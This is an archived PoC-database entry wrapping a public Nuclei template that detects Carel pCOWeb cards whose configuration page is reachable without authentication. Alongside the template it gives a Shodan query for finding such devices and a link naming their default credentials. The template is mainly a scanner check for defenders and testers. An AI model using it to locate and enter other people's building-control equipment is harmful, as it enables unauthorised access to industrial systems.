---
title: 'pcoweb-unauth: pCOWeb - Unauth'
cve: ''
severity: 高危
type: ''
vendor: ''
product: pCOWeb
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/pcoweb-unauth.yaml
biupoc_url: https://poc.biu.life/ti/-hXGbVpYFlvQApSho_b9_KRYObWR8Gf-9u2W0JCN2QcWW6fkXcNCKFbWPPfVKIt1pohG
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/pcoweb-unauth.yaml
- https://www.redteam-pentesting.de/de/advisories/rt-sa-2019-014/
- https://nvd.nist.gov/vuln/detail/CVE-2019-13549
- https://seclists.org/fulldisclosure/2019/Oct/46
- https://cxsecurity.com/issue/WLB-2022070011
- https://nvd.nist.gov/vuln/detail/CVE-2022-37122
- https://sergiusechel.medium.com/insecure-permissions-in-glen-dimplex-deutschland-gmbh-implementation-of-carel-pcoweb-configuration-ca3896f24835
- https://s4e.io/tools/pcoweb-security-misconfiguration-scanner
- https://www.carel.com/product/pcoweb-card
---

# pcoweb-unauth: pCOWeb - Unauth

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-hXGbVpYFlvQApSho_b9_KRYObWR8Gf-9u2W0JCN2QcWW6fkXcNCKFbWPPfVKIt1pohG) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：pCOWeb
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: pcoweb-unauth

info:
  name: pCOWeb - Unauth
  author: ritikchaddha
  severity: high
  reference:
    - https://docs.librenms.org/Support/Device-Notes/Carel-pCOweb-Devices/#:~:text=Accessing%20the%20pCOWeb%20card,-Log%20on%20to&text=The%20default%20username%20and%20password%20is%20admin%2Ffadmin%20.
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"pCOWeb"
  tags: pcoweb,unauth,misconfig,exposure,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/config/pw_left_bar.html"

    host-redirects: true
    max-redirects: 2
    matchers-condition: and
    matchers:
      - type: word
        part: response
        words:
          - "System is using"
          - "pCOWeb"
          - "Configuration"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100c408301d21534ed656bc80a65d547a45a40a01f61a64d95c9a7946abaf1f8c55022003917d4868e088d441b3eead446f80b30b75af3bfb1632e974fc15a9303c12b7:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_pcoweb-unauth-pcoweb-unauth.yaml`](../../pocs/2025/2025_pcoweb-unauth-pcoweb-unauth.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/pcoweb-unauth.yaml
- https://www.redteam-pentesting.de/de/advisories/rt-sa-2019-014/
- https://nvd.nist.gov/vuln/detail/CVE-2019-13549
- https://seclists.org/fulldisclosure/2019/Oct/46
- https://cxsecurity.com/issue/WLB-2022070011
- https://nvd.nist.gov/vuln/detail/CVE-2022-37122
- https://sergiusechel.medium.com/insecure-permissions-in-glen-dimplex-deutschland-gmbh-implementation-of-carel-pcoweb-configuration-ca3896f24835
- https://s4e.io/tools/pcoweb-security-misconfiguration-scanner
- https://www.carel.com/product/pcoweb-card
